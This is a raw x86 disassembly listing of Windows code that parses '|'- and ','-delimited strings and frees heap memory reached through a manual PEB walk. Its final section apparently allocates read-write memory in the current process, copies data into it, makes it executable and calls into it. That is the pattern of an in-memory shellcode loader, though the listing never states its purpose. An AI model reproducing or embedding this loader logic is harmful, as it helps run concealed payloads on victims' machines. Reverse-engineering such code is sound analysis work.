000015af: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000015b7: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000015bb: 89 7c 24 04                mov dword ptr [esp + 4], edi
000015bf: 89 04 24                   mov dword ptr [esp], eax
000015c2: c7 44 24 48 00 00 00 00    mov dword ptr [esp + 0x48], 0
000015ca: e8 d1 eb ff ff             call 0x1a0
000015cf: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000015d7: 89 84 24 c0 00 00 00       mov dword ptr [esp + 0xc0], eax
000015de: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000015e5: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000015e9: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000015ed: 89 7c 24 04                mov dword ptr [esp + 4], edi
000015f1: 89 04 24                   mov dword ptr [esp], eax
000015f4: e8 a7 eb ff ff             call 0x1a0
000015f9: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001601: 89 84 24 c4 00 00 00       mov dword ptr [esp + 0xc4], eax
00001608: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000160f: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001613: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001617: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000161b: 89 04 24                   mov dword ptr [esp], eax
0000161e: e8 7d eb ff ff             call 0x1a0
00001623: 85 c0                      test eax, eax
00001625: 74 45                      je 0x166c
00001627: 89 c5                      mov ebp, eax
00001629: 8d 84 24 c8 00 00 00       lea eax, [esp + 0xc8]
00001630: 89 44 24 08                mov dword ptr [esp + 8], eax
00001634: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000163b: 89 6c 24 04                mov dword ptr [esp + 4], ebp
0000163f: 89 04 24                   mov dword ptr [esp], eax
00001642: e8 69 0a 00 00             call 0x20b0
00001647: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
0000164d: 89 6c 24 08                mov dword ptr [esp + 8], ebp
00001651: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001659: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
0000165c: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
0000165f: 89 04 24                   mov dword ptr [esp], eax
00001662: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001669: 83 ec 0c                   sub esp, 0xc
0000166c: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001673: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
0000167b: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
0000167f: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001683: 89 7c 24 04                mov dword ptr [esp + 4], edi
00001687: 89 04 24                   mov dword ptr [esp], eax
0000168a: e8 11 eb ff ff             call 0x1a0
0000168f: 89 44 24 28                mov dword ptr [esp + 0x28], eax
00001693: 89 c1                      mov ecx, eax
00001695: 85 c0                      test eax, eax
00001697: 74 1e                      je 0x16b7
00001699: 8d 84 24 cc 00 00 00       lea eax, [esp + 0xcc]
000016a0: 89 4c 24 04                mov dword ptr [esp + 4], ecx
000016a4: 89 44 24 08                mov dword ptr [esp + 8], eax
000016a8: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000016af: 89 04 24                   mov dword ptr [esp], eax
000016b2: e8 f9 09 00 00             call 0x20b0
000016b7: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000016be: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000016c6: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000016ca: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000016ce: 89 7c 24 04                mov dword ptr [esp + 4], edi
000016d2: 89 04 24                   mov dword ptr [esp], eax
000016d5: e8 c6 ea ff ff             call 0x1a0
000016da: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
000016de: 89 c1                      mov ecx, eax
000016e0: 85 c0                      test eax, eax
000016e2: 74 1e                      je 0x1702
000016e4: 8d 84 24 d0 00 00 00       lea eax, [esp + 0xd0]
000016eb: 89 4c 24 04                mov dword ptr [esp + 4], ecx
000016ef: 89 44 24 08                mov dword ptr [esp + 8], eax
000016f3: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000016fa: 89 04 24                   mov dword ptr [esp], eax
000016fd: e8 ae 09 00 00             call 0x20b0
00001702: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001709: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001711: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001715: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001719: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000171d: 89 04 24                   mov dword ptr [esp], eax
00001720: e8 7b ea ff ff             call 0x1a0
00001725: 89 44 24 30                mov dword ptr [esp + 0x30], eax
00001729: 89 c1                      mov ecx, eax
0000172b: 85 c0                      test eax, eax
0000172d: 74 1e                      je 0x174d
0000172f: 8d 84 24 d4 00 00 00       lea eax, [esp + 0xd4]
00001736: 89 4c 24 04                mov dword ptr [esp + 4], ecx
0000173a: 89 44 24 08                mov dword ptr [esp + 8], eax
0000173e: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001745: 89 04 24                   mov dword ptr [esp], eax
00001748: e8 63 09 00 00             call 0x20b0
0000174d: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001754: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
0000175c: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001760: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001764: 89 7c 24 04                mov dword ptr [esp + 4], edi
00001768: 89 04 24                   mov dword ptr [esp], eax
0000176b: e8 30 ea ff ff             call 0x1a0
00001770: 89 44 24 34                mov dword ptr [esp + 0x34], eax
00001774: 89 c1                      mov ecx, eax
00001776: 85 c0                      test eax, eax
00001778: 74 1e                      je 0x1798
0000177a: 8d 84 24 d8 00 00 00       lea eax, [esp + 0xd8]
00001781: 89 4c 24 04                mov dword ptr [esp + 4], ecx
00001785: 89 44 24 08                mov dword ptr [esp + 8], eax
00001789: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001790: 89 04 24                   mov dword ptr [esp], eax
00001793: e8 18 09 00 00             call 0x20b0
00001798: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000179f: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000017a7: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000017ab: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000017af: 89 7c 24 04                mov dword ptr [esp + 4], edi
000017b3: 89 04 24                   mov dword ptr [esp], eax
000017b6: e8 e5 e9 ff ff             call 0x1a0
000017bb: 89 04 24                   mov dword ptr [esp], eax
000017be: e8 ad 08 00 00             call 0x2070
000017c3: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000017cb: 89 84 24 ec 00 00 00       mov dword ptr [esp + 0xec], eax
000017d2: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000017d9: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000017dd: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000017e1: 89 7c 24 04                mov dword ptr [esp + 4], edi
000017e5: 89 04 24                   mov dword ptr [esp], eax
000017e8: e8 b3 e9 ff ff             call 0x1a0
000017ed: 89 04 24                   mov dword ptr [esp], eax
000017f0: 89 44 24 38                mov dword ptr [esp + 0x38], eax
000017f4: e8 77 08 00 00             call 0x2070
000017f9: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001801: 89 84 24 e8 00 00 00       mov dword ptr [esp + 0xe8], eax
00001808: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000180f: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001813: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001817: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000181b: 89 04 24                   mov dword ptr [esp], eax
0000181e: e8 7d e9 ff ff             call 0x1a0
00001823: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
0000182b: 89 84 24 90 00 00 00       mov dword ptr [esp + 0x90], eax
00001832: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001839: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
0000183d: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001841: 89 7c 24 04                mov dword ptr [esp + 4], edi
00001845: 89 04 24                   mov dword ptr [esp], eax
00001848: e8 53 e9 ff ff             call 0x1a0
0000184d: 89 04 24                   mov dword ptr [esp], eax
00001850: 89 44 24 3c                mov dword ptr [esp + 0x3c], eax
00001854: e8 17 08 00 00             call 0x2070
00001859: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001861: 89 84 24 e4 00 00 00       mov dword ptr [esp + 0xe4], eax
00001868: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000186f: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001873: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001877: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000187b: 89 04 24                   mov dword ptr [esp], eax
0000187e: e8 1d e9 ff ff             call 0x1a0
00001883: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
0000188b: 89 84 24 f4 00 00 00       mov dword ptr [esp + 0xf4], eax
00001892: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001899: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
0000189d: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000018a1: 89 7c 24 04                mov dword ptr [esp + 4], edi
000018a5: 89 04 24                   mov dword ptr [esp], eax
000018a8: e8 f3 e8 ff ff             call 0x1a0
000018ad: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000018b5: 89 84 24 f0 00 00 00       mov dword ptr [esp + 0xf0], eax
000018bc: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000018c3: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000018c7: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000018cb: 89 7c 24 04                mov dword ptr [esp + 4], edi
000018cf: 89 04 24                   mov dword ptr [esp], eax
000018d2: e8 c9 e8 ff ff             call 0x1a0
000018d7: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000018df: 89 84 24 dc 00 00 00       mov dword ptr [esp + 0xdc], eax
000018e6: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000018ed: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000018f1: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000018f5: 89 7c 24 04                mov dword ptr [esp + 4], edi
000018f9: 89 04 24                   mov dword ptr [esp], eax
000018fc: e8 9f e8 ff ff             call 0x1a0
00001901: 89 84 24 94 00 00 00       mov dword ptr [esp + 0x94], eax
00001908: eb 66                      jmp 0x1970
0000190a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001910: 8d 84 84 98 00 00 00       lea eax, [esp + eax*4 + 0x98]
00001917: 89 6c 24 04                mov dword ptr [esp + 4], ebp
0000191b: 89 44 24 08                mov dword ptr [esp + 8], eax
0000191f: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001926: 89 04 24                   mov dword ptr [esp], eax
00001929: e8 82 07 00 00             call 0x20b0
0000192e: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001934: 89 6c 24 08                mov dword ptr [esp + 8], ebp
00001938: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001940: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001943: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001946: 89 04 24                   mov dword ptr [esp], eax
00001949: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001950: 83 ec 0c                   sub esp, 0xc
00001953: 8b 84 24 e0 00 00 00       mov eax, dword ptr [esp + 0xe0]
0000195a: 8b 94 84 98 00 00 00       mov edx, dword ptr [esp + eax*4 + 0x98]
00001961: 80 3a 7c                   cmp byte ptr [edx], 0x7c
00001964: 74 51                      je 0x19b7
00001966: 83 c0 01                   add eax, 1
00001969: 89 84 24 e0 00 00 00       mov dword ptr [esp + 0xe0], eax
00001970: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001977: c7 44 24 10 2c 00 00 00    mov dword ptr [esp + 0x10], 0x2c
0000197f: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001983: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001987: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000198b: 89 04 24                   mov dword ptr [esp], eax
0000198e: e8 0d e8 ff ff             call 0x1a0
00001993: 89 c5                      mov ebp, eax
00001995: 8b 84 24 e0 00 00 00       mov eax, dword ptr [esp + 0xe0]
0000199c: 85 ed                      test ebp, ebp
0000199e: 0f 85 6c ff ff ff          jne 0x1910
000019a4: 8b b4 84 94 00 00 00       mov esi, dword ptr [esp + eax*4 + 0x94]
000019ab: 89 34 24                   mov dword ptr [esp], esi
000019ae: e8 7d 0b 00 00             call 0x2530
000019b3: c6 04 06 00                mov byte ptr [esi + eax], 0
000019b7: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
000019bb: 89 84 24 f8 00 00 00       mov dword ptr [esp + 0xf8], eax
000019c2: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000019c9: 89 04 24                   mov dword ptr [esp], eax
000019cc: e8 ef ef ff ff             call 0x9c0
000019d1: 8b 94 24 c0 00 00 00       mov edx, dword ptr [esp + 0xc0]
000019d8: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000019de: 89 54 24 08                mov dword ptr [esp + 8], edx
000019e2: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000019ea: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000019ed: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000019f0: 89 04 24                   mov dword ptr [esp], eax
000019f3: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
000019fa: 83 ec 0c                   sub esp, 0xc
000019fd: 8b 94 24 c4 00 00 00       mov edx, dword ptr [esp + 0xc4]
00001a04: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a0a: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a0e: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a16: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001a19: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001a1c: 89 04 24                   mov dword ptr [esp], eax
00001a1f: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001a26: 83 ec 0c                   sub esp, 0xc
00001a29: 8b 94 24 c8 00 00 00       mov edx, dword ptr [esp + 0xc8]
00001a30: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a36: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a3a: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a42: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001a45: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001a48: 89 04 24                   mov dword ptr [esp], eax
00001a4b: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001a52: 83 ec 0c                   sub esp, 0xc
00001a55: 8b 94 24 cc 00 00 00       mov edx, dword ptr [esp + 0xcc]
00001a5c: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a62: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a66: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a6e: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001a71: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001a74: 89 04 24                   mov dword ptr [esp], eax
00001a77: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001a7e: 83 ec 0c                   sub esp, 0xc
00001a81: 8b 94 24 d0 00 00 00       mov edx, dword ptr [esp + 0xd0]
00001a88: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a8e: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a92: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a9a: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001a9d: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001aa0: 89 04 24                   mov dword ptr [esp], eax
00001aa3: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001aaa: 83 ec 0c                   sub esp, 0xc
00001aad: 8b 94 24 d4 00 00 00       mov edx, dword ptr [esp + 0xd4]
00001ab4: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001aba: 89 54 24 08                mov dword ptr [esp + 8], edx
00001abe: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001ac6: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001ac9: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001acc: 89 04 24                   mov dword ptr [esp], eax
00001acf: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001ad6: 83 ec 0c                   sub esp, 0xc
00001ad9: 8b 94 24 d8 00 00 00       mov edx, dword ptr [esp + 0xd8]
00001ae0: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001ae6: 89 54 24 08                mov dword ptr [esp + 8], edx
00001aea: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001af2: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001af5: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001af8: 89 04 24                   mov dword ptr [esp], eax
00001afb: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b02: 83 ec 0c                   sub esp, 0xc
00001b05: 8b 7c 24 38                mov edi, dword ptr [esp + 0x38]
00001b09: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b0f: 89 7c 24 08                mov dword ptr [esp + 8], edi
00001b13: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b1b: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b1e: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b21: 89 04 24                   mov dword ptr [esp], eax
00001b24: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b2b: 83 ec 0c                   sub esp, 0xc
00001b2e: 8b 94 24 90 00 00 00       mov edx, dword ptr [esp + 0x90]
00001b35: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b3b: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b3f: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b47: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b4a: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b4d: 89 04 24                   mov dword ptr [esp], eax
00001b50: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b57: 83 ec 0c                   sub esp, 0xc
00001b5a: 8b 4c 24 3c                mov ecx, dword ptr [esp + 0x3c]
00001b5e: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b64: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001b68: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b70: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b73: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b76: 89 04 24                   mov dword ptr [esp], eax
00001b79: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b80: 83 ec 0c                   sub esp, 0xc
00001b83: 8b 94 24 f4 00 00 00       mov edx, dword ptr [esp + 0xf4]
00001b8a: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b90: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b94: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b9c: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b9f: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001ba2: 89 04 24                   mov dword ptr [esp], eax
00001ba5: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001bac: 83 ec 0c                   sub esp, 0xc
00001baf: 8b 94 24 f0 00 00 00       mov edx, dword ptr [esp + 0xf0]
00001bb6: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001bbc: 89 54 24 08                mov dword ptr [esp + 8], edx
00001bc0: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001bc8: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001bcb: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001bce: 89 04 24                   mov dword ptr [esp], eax
00001bd1: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001bd8: 83 ec 0c                   sub esp, 0xc
00001bdb: 8b 94 24 dc 00 00 00       mov edx, dword ptr [esp + 0xdc]
00001be2: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001be8: 89 54 24 08                mov dword ptr [esp + 8], edx
00001bec: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001bf4: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001bf7: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001bfa: 89 04 24                   mov dword ptr [esp], eax
00001bfd: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c04: 83 ec 0c                   sub esp, 0xc
00001c07: 8b 94 24 94 00 00 00       mov edx, dword ptr [esp + 0x94]
00001c0e: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c14: 89 54 24 08                mov dword ptr [esp + 8], edx
00001c18: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c20: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c23: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c26: 89 04 24                   mov dword ptr [esp], eax
00001c29: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c30: 83 ec 0c                   sub esp, 0xc
00001c33: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c39: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001c3d: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c45: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c48: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c4b: 89 04 24                   mov dword ptr [esp], eax
00001c4e: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c55: 83 ec 0c                   sub esp, 0xc
00001c58: 8b 7c 24 28                mov edi, dword ptr [esp + 0x28]
00001c5c: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c62: 89 7c 24 08                mov dword ptr [esp + 8], edi
00001c66: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c6e: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c71: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c74: 89 04 24                   mov dword ptr [esp], eax
00001c77: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c7e: 83 ec 0c                   sub esp, 0xc
00001c81: 8b 4c 24 2c                mov ecx, dword ptr [esp + 0x2c]
00001c85: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c8b: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001c8f: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c97: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c9a: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c9d: 89 04 24                   mov dword ptr [esp], eax
00001ca0: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001ca7: 83 ec 0c                   sub esp, 0xc
00001caa: 8b 7c 24 30                mov edi, dword ptr [esp + 0x30]
00001cae: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001cb4: 89 7c 24 08                mov dword ptr [esp + 8], edi
00001cb8: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001cc0: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001cc3: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001cc6: 89 04 24                   mov dword ptr [esp], eax
00001cc9: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001cd0: 83 ec 0c                   sub esp, 0xc
00001cd3: 8b 74 24 34                mov esi, dword ptr [esp + 0x34]
00001cd7: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001cdd: 89 74 24 08                mov dword ptr [esp + 8], esi
00001ce1: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001ce9: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001cec: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001cef: 89 04 24                   mov dword ptr [esp], eax
00001cf2: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001cf9: 83 ec 0c                   sub esp, 0xc
00001cfc: 8b 84 24 e0 00 00 00       mov eax, dword ptr [esp + 0xe0]
00001d03: 85 c0                      test eax, eax
00001d05: 7e 41                      jle 0x1d48
00001d07: 31 db                      xor ebx, ebx
00001d09: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001d10: 8b 94 9c 98 00 00 00       mov edx, dword ptr [esp + ebx*4 + 0x98]
00001d17: 83 c3 01                   add ebx, 1
00001d1a: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001d20: 89 54 24 08                mov dword ptr [esp + 8], edx
00001d24: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001d2c: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001d2f: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001d32: 89 04 24                   mov dword ptr [esp], eax
00001d35: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001d3c: 83 ec 0c                   sub esp, 0xc
00001d3f: 39 9c 24 e0 00 00 00       cmp dword ptr [esp + 0xe0], ebx
00001d46: 7f c8                      jg 0x1d10
00001d48: 8b 84 24 00 01 00 00       mov eax, dword ptr [esp + 0x100]
00001d4f: 8d 74 24 4c                lea esi, [esp + 0x4c]
00001d53: 8d 5c 24 50                lea ebx, [esp + 0x50]
00001d57: c7 44 24 18 04 00 00 00    mov dword ptr [esp + 0x18], 4
00001d5f: c7 44 24 14 00 30 00 00    mov dword ptr [esp + 0x14], 0x3000
00001d67: 89 44 24 4c                mov dword ptr [esp + 0x4c], eax
00001d6b: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001d72: 89 74 24 10                mov dword ptr [esp + 0x10], esi
00001d76: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00001d7e: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001d82: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
00001d8a: 89 04 24                   mov dword ptr [esp], eax
00001d8d: c7 44 24 50 00 00 00 00    mov dword ptr [esp + 0x50], 0
00001d95: e8 f6 08 00 00             call 0x2690
00001d9a: 85 c0                      test eax, eax
00001d9c: 0f 88 c3 00 00 00          js 0x1e65
00001da2: 8b 44 24 50                mov eax, dword ptr [esp + 0x50]
00001da6: 85 c0                      test eax, eax
00001da8: 0f 84 85 00 00 00          je 0x1e33
00001dae: 8b 94 24 00 01 00 00       mov edx, dword ptr [esp + 0x100]
00001db5: 89 04 24                   mov dword ptr [esp], eax
00001db8: 89 54 24 08                mov dword ptr [esp + 8], edx
00001dbc: 8b 94 24 fc 00 00 00       mov edx, dword ptr [esp + 0xfc]
00001dc3: 89 54 24 04                mov dword ptr [esp + 4], edx
00001dc7: e8 84 06 00 00             call 0x2450
00001dcc: 8b 94 24 fc 00 00 00       mov edx, dword ptr [esp + 0xfc]
00001dd3: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001dd9: 89 54 24 08                mov dword ptr [esp + 8], edx
00001ddd: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001de5: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001de8: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001deb: 89 04 24                   mov dword ptr [esp], eax
00001dee: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001df5: 83 ec 0c                   sub esp, 0xc
00001df8: 8d 44 24 54                lea eax, [esp + 0x54]
00001dfc: c7 44 24 10 20 00 00 00    mov dword ptr [esp + 0x10], 0x20
00001e04: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00001e08: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001e0f: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001e13: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001e17: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
00001e1f: 89 04 24                   mov dword ptr [esp], eax
00001e22: c7 44 24 54 00 00 00 00    mov dword ptr [esp + 0x54], 0
00001e2a: e8 11 09 00 00             call 0x2740
00001e2f: ff 54 24 50                call dword ptr [esp + 0x50]
00001e33: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
